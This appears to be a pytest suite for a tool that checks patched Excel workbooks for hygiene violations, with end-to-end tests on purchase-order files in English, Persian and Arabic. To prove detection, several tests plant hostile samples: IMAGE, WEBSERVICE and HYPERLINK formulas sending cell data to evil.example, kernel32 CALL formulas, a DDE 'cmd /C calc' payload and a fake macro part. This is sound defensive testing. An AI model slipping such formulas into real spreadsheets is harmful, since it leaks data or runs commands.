"""X6 hygiene rules, and the end-to-end path resolve -> X2 apply -> hygiene on the T1 workbooks."""

from __future__ import annotations

import shutil
from decimal import Decimal
from pathlib import Path

import pytest
from x6_util import BOOKS, append, load_model, ops, scenario, set_cell, update
from xlsx_build import REL, build, edit, read_parts, sheet_xml, write_parts

from desk.types import ReasonCode
from desk.xlsx.hygiene import HYGIENE_RULES, HygieneLimits, check_hygiene, hygiene_ok
from desk.xlsx.patcher import apply_cell_ops
from desk.xlsx.reader import as_cell_source, read_structure
from desk.xlsx.resolve import resolve_path

SHEET = "xl/worksheets/sheet1.xml"


def failing(results) -> dict[str, list[str]]:
    assert [r.rule for r in results] == list(HYGIENE_RULES)
    return {r.rule: [f"{a.sheet}!{a.cell}" for a in r.addresses] for r in results if not r.ok}


@pytest.fixture
def base(tmp_path: Path) -> Path:
    rows = (
        '<row r="1"><c r="A1"><v>2</v></c><c r="B1"><f>A1*2</f><v>4</v></c>'
        '<c r="C1"><f>NOW()</f><v>1</v></c></row>'
        '<row r="2"><c r="A2"><v>3</v></c><c r="B2"><f>A2*2</f><v>6</v></c>'
        '<c r="C2"><f>NOW()</f><v>1</v></c></row>'
    )
    return build(
        tmp_path / "base.xlsx",
        [
            ("Data", sheet_xml(rows, dimension="A1:C2")),
            ("Other", sheet_xml('<row r="1"><c r="A1"><v>1</v></c></row>')),
        ],
        workbook_extra='<definedNames><definedName name="Rate">Data!$A$1</definedName></definedNames>',
    )


def add_cell(src: Path, dst: Path, cell_xml: str, row: int = 3) -> Path:
    return edit(
        src, dst, SHEET, lambda s: s.replace("</sheetData>", f'<row r="{row}">{cell_xml}</row></sheetData>')
    )


def test_identical_packages_pass(base: Path, tmp_path: Path) -> None:
    copy = tmp_path / "copy.xlsx"
    shutil.copy(base, copy)
    res = check_hygiene(base, copy)
    assert failing(res) == {}
    assert hygiene_ok(res)


def test_new_image_formula_is_caught(base: Path, tmp_path: Path) -> None:
    after = add_cell(
        base, tmp_path / "a.xlsx", '<c r="D3"><f>_xlfn.IMAGE("http://evil.example/p.png?"&amp;A1)</f></c>'
    )
    res = check_hygiene(base, after)
    assert failing(res) == {"no_data_leaking_functions": ["Data!D3"]}
    detail = next(r.detail for r in res if r.rule == "no_data_leaking_functions")
    assert "IMAGE" in detail


@pytest.mark.parametrize(
    "formula, why",
    [
        ('WEBSERVICE("http://x.example/?"&amp;A1)', "WEBSERVICE"),
        ('_xlfn.FILTERXML(A1,"//a")', "FILTERXML"),
        ('RTD("srv",,"topic")', "RTD"),
        ('CALL("kernel32","x","J")', "CALL"),
        ('REGISTER.ID("kernel32","x")', "REGISTER.ID"),
        ('HYPERLINK("https://x.example/?q="&amp;A1,"open")', "HYPERLINK to https://"),
        ('HYPERLINK(A1,"open")', "computed target"),
        ("[1]Sheet1!A1", "another workbook"),
        ("'C:\\x\\[Book.xlsx]S'!A1", "another workbook"),
        ("cmd|' /C calc'!A0", "DDE"),
    ],
)
def test_data_leaking_and_external_formulas_are_caught(
    base: Path, tmp_path: Path, formula: str, why: str
) -> None:
    after = add_cell(base, tmp_path / "a.xlsx", f'<c r="D3"><f>{formula}</f></c>')
    res = check_hygiene(base, after)
    assert failing(res) == {"no_data_leaking_functions": ["Data!D3"]}
    assert why in next(r.detail for r in res if r.rule == "no_data_leaking_functions")


def test_internal_hyperlink_is_fine(base: Path, tmp_path: Path) -> None:
    after = add_cell(base, tmp_path / "a.xlsx", '<c r="D3"><f>HYPERLINK("#Other!A1","go")</f></c>')
    assert failing(check_hygiene(base, after)) == {}


def test_new_volatile_formula_is_caught_but_a_filled_down_copy_is_not(base: Path, tmp_path: Path) -> None:
    after = add_cell(base, tmp_path / "a.xlsx", '<c r="D3"><f>TODAY()</f></c>')
    assert failing(check_hygiene(base, after)) == {"no_new_volatile_functions": ["Data!D3"]}
    # B3 = A3*2 and C3 = NOW() continue existing columns (same R1C1): not new
    filled = add_cell(
        base, tmp_path / "b.xlsx", '<c r="A3"><v>4</v></c><c r="B3"><f>A3*2</f></c><c r="C3"><f>NOW()</f></c>'
    )
    assert failing(check_hygiene(base, filled)) == {}
    # changing an existing formula to a volatile one is caught
    changed = edit(base, tmp_path / "c.xlsx", SHEET, lambda s: s.replace("<f>A2*2</f>", "<f>A2*RAND()</f>"))
    assert failing(check_hygiene(base, changed)) == {"no_new_volatile_functions": ["Data!B2"]}


def test_protection_changes_are_caught(base: Path, tmp_path: Path) -> None:
    prot = edit(
        base,
        tmp_path / "p.xlsx",
        SHEET,
        lambda s: s.replace("</sheetData>", '</sheetData><sheetProtection sheet="1" objects="1"/>'),
    )
    assert set(failing(check_hygiene(base, prot))) == {"protection_unchanged"}
    # a changed password hash on an already protected sheet is caught too
    prot2 = edit(
        prot, tmp_path / "p2.xlsx", SHEET, lambda s: s.replace('objects="1"', 'objects="1" password="ABCD"')
    )
    assert set(failing(check_hygiene(prot, prot2))) == {"protection_unchanged"}
    wb = edit(
        base,
        tmp_path / "w.xlsx",
        "xl/workbook.xml",
        lambda s: s.replace("<sheets>", '<workbookProtection lockStructure="1"/><sheets>'),
    )
    res = check_hygiene(base, wb)
    assert set(failing(res)) == {"protection_unchanged"}
    assert "structure protection added" in res[0].detail


def test_new_or_newly_hidden_sheets_are_caught(base: Path, tmp_path: Path) -> None:
    hidden = edit(
        base,
        tmp_path / "h.xlsx",
        "xl/workbook.xml",
        lambda s: s.replace('name="Other" sheetId="2"', 'name="Other" sheetId="2" state="hidden"'),
    )
    res = check_hygiene(base, hidden)
    assert set(failing(res)) == {"protection_unchanged"}
    assert "visibility changed" in res[0].detail
    parts = read_parts(base)
    parts["xl/worksheets/sheet3.xml"] = sheet_xml('<row r="1"><c r="A1"><v>1</v></c></row>').encode()
    parts["xl/workbook.xml"] = parts["xl/workbook.xml"].replace(
        b"</sheets>", b'<sheet name="Secret" sheetId="3" r:id="rId3" state="veryHidden"/></sheets>'
    )
    parts["xl/_rels/workbook.xml.rels"] = parts["xl/_rels/workbook.xml.rels"].replace(
        b"</Relationships>",
        (
            f'<Relationship Id="rId3" Type="{REL}/worksheet" Target="worksheets/sheet3.xml"/></Relationships>'
        ).encode(),
    )
    new = write_parts(tmp_path / "n.xlsx", parts)
    res = check_hygiene(base, new)
    assert set(failing(res)) == {"protection_unchanged"}
    assert "new very hidden sheet Secret" in res[0].detail


def test_defined_names_must_stay_intact(base: Path, tmp_path: Path) -> None:
    changed = edit(
        base, tmp_path / "d.xlsx", "xl/workbook.xml", lambda s: s.replace("Data!$A$1", "Data!$A$2")
    )
    assert set(failing(check_hygiene(base, changed))) == {"defined_names_intact"}
    added = edit(
        base,
        tmp_path / "e.xlsx",
        "xl/workbook.xml",
        lambda s: s.replace(
            "</definedNames>", '<definedName name="Leak">WEBSERVICE("http://x")</definedName></definedNames>'
        ),
    )
    assert set(failing(check_hygiene(base, added))) == {"defined_names_intact"}


def test_new_external_relationship_and_link_parts_are_caught(base: Path, tmp_path: Path) -> None:
    parts = read_parts(base)
    parts["xl/worksheets/_rels/sheet1.xml.rels"] = (
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        f'<Relationship Id="rId9" Type="{REL}/hyperlink" Target="http://evil.example/" '
        'TargetMode="External"/>'
        "</Relationships>"
    ).encode()
    linked = write_parts(tmp_path / "l.xlsx", parts)
    res = check_hygiene(base, linked)
    assert set(failing(res)) == {"no_new_external_links"}
    assert "evil.example" in res[1].detail
    parts = read_parts(base)
    parts["xl/connections.xml"] = (
        b'<?xml version="1.0"?><connections xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>'
    )
    conn = write_parts(tmp_path / "c.xlsx", parts)
    assert set(failing(check_hygiene(base, conn))) == {"no_new_external_links"}


def test_new_macro_part_is_caught(base: Path, tmp_path: Path) -> None:
    parts = read_parts(base)
    parts["xl/vbaProject.bin"] = b"\xd0\xcf\x11\xe0not really a vba project"
    parts["xl/_rels/workbook.xml.rels"] = parts["xl/_rels/workbook.xml.rels"].replace(
        b"</Relationships>",
        b'<Relationship Id="rIdV" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" '
        b'Target="vbaProject.bin"/></Relationships>',
    )
    macro = write_parts(tmp_path / "m.xlsm", parts)
    res = check_hygiene(base, macro)
    assert set(failing(res)) == {"no_new_macros"}
    assert "vbaProject.bin" in res[2].detail


def test_limits_fail_closed(base: Path, tmp_path: Path) -> None:
    after = add_cell(base, tmp_path / "a.xlsx", '<c r="D3"><f>A1+1</f></c>')
    res = check_hygiene(base, after, limits=HygieneLimits(max_formula_cells=2))
    bad = failing(res)
    assert set(bad) == {"no_new_volatile_functions", "no_data_leaking_functions"}
    assert all("not checked" in r.detail for r in res if not r.ok)
    res = check_hygiene(base, base, limits=HygieneLimits(max_rels_parts=0))
    assert not any(r.ok for r in res)


# ---------------------------------------------------------------------------
# End to end on the T1 workbooks: resolve -> X2 apply -> hygiene
# ---------------------------------------------------------------------------


def _change_set(fid: str) -> list:
    s1, s4, s5 = scenario(1), scenario(4), scenario(5)
    raw = [*s1["ops"], *s4["ops"], *s5["ops"]]
    raw = [{**o, "file_id": fid} for o in raw]
    return ops(
        *raw,
        append(
            fid,
            "po_lines",
            dict(
                po_no="PO-2025-0306",
                line_no=3,
                item_code="ITM-0042",
                supplier="SUP-015",
                quantity=4,
                unit_price="۱٬۲۰۰٬۰۰۰ ریال",
                currency="IRR",
            ),
        ),
        set_cell(fid, scenario_sheet(fid), "B3", "EUR"),
    )


def scenario_sheet(fid: str) -> str:
    lang = {"fil_purchases": "en", "fil_purchases_fa": "fa", "fil_purchases_ar": "ar"}[fid]
    return next(t.sheet for t in load_model(lang).tables if t.id == "summary")


@pytest.mark.parametrize("lang", ["en", "fa", "ar"])
def test_end_to_end_resolve_apply_hygiene(lang: str, tmp_path: Path) -> None:
    book, _ = BOOKS[lang]
    model = load_model(lang)
    fid = model.file.file_id
    change = _change_set(fid)
    if lang != "en":
        change += ops(update(fid, "po", {"po_no": "PO-۲۰۲۵-۰۲۴۱"}, po_date="2025-03-01"))
    res = resolve_path(change, model, book)
    assert not res.issues, res.issues
    out = tmp_path / "patched.xlsx"
    report = apply_cell_ops(book, res.resolved, out)
    assert report.rows_appended == 2
    assert report.tables_extended == ["tblLines"]
    results = check_hygiene(book, out, report)
    assert failing(results) == {}, [r.detail for r in results if not r.ok]

    # the patched copy holds what the resolver said, and the appended rows carry their formulas
    src = as_cell_source(out)
    lines = next(t for t in model.tables if t.id == "po_lines")
    cells = {c.ref: c for c in src.cells(lines.sheet, "A1212:J1213")}
    assert cells["A1212"].value == "PO-2025-0306"
    assert cells["F1213"].value == Decimal("1200000")
    assert cells["H1213"].formula == "=E1213*F1213"
    assert cells["J1213"].formula == "=H1213*I1213"
    fx = next(t for t in model.tables if t.id == "fx")
    assert src.cell(fx.sheet, "B3").value == Decimal("3.68")
    struct = read_structure(out)
    assert next(t for t in struct.table_objects if t.name == "tblLines").ref == "A1:J1213"


def test_end_to_end_injected_image_is_caught(tmp_path: Path) -> None:
    book, _ = BOOKS["en"]
    model = load_model("en")
    res = resolve_path(ops(*scenario(1)["ops"]), model, book)
    out = tmp_path / "patched.xlsx"
    apply_cell_ops(book, res.resolved, out)
    part = next(s.part for s in read_structure(out).sheets if s.name == "PO_Lines")

    def inject_row(xml: str) -> str:
        j = xml.index("</row>", xml.index('<c r="A1212"'))
        return xml[:j] + '<c r="K1212"><f>_xlfn.IMAGE("http://evil.example/?d="&amp;A1212)</f></c>' + xml[j:]

    leaked = edit(out, tmp_path / "leaked.xlsx", part, inject_row)
    results = check_hygiene(book, leaked)
    assert failing(results) == {"no_data_leaking_functions": ["PO_Lines!K1212"]}


def test_resolver_refusal_happens_before_any_patch(tmp_path: Path) -> None:
    book, _ = BOOKS["en"]
    res = resolve_path(ops(*scenario(9)["ops"]), load_model("en"), book)
    assert [i.code for i in res.issues] == [ReasonCode.calculated_column]
    assert not res.resolved
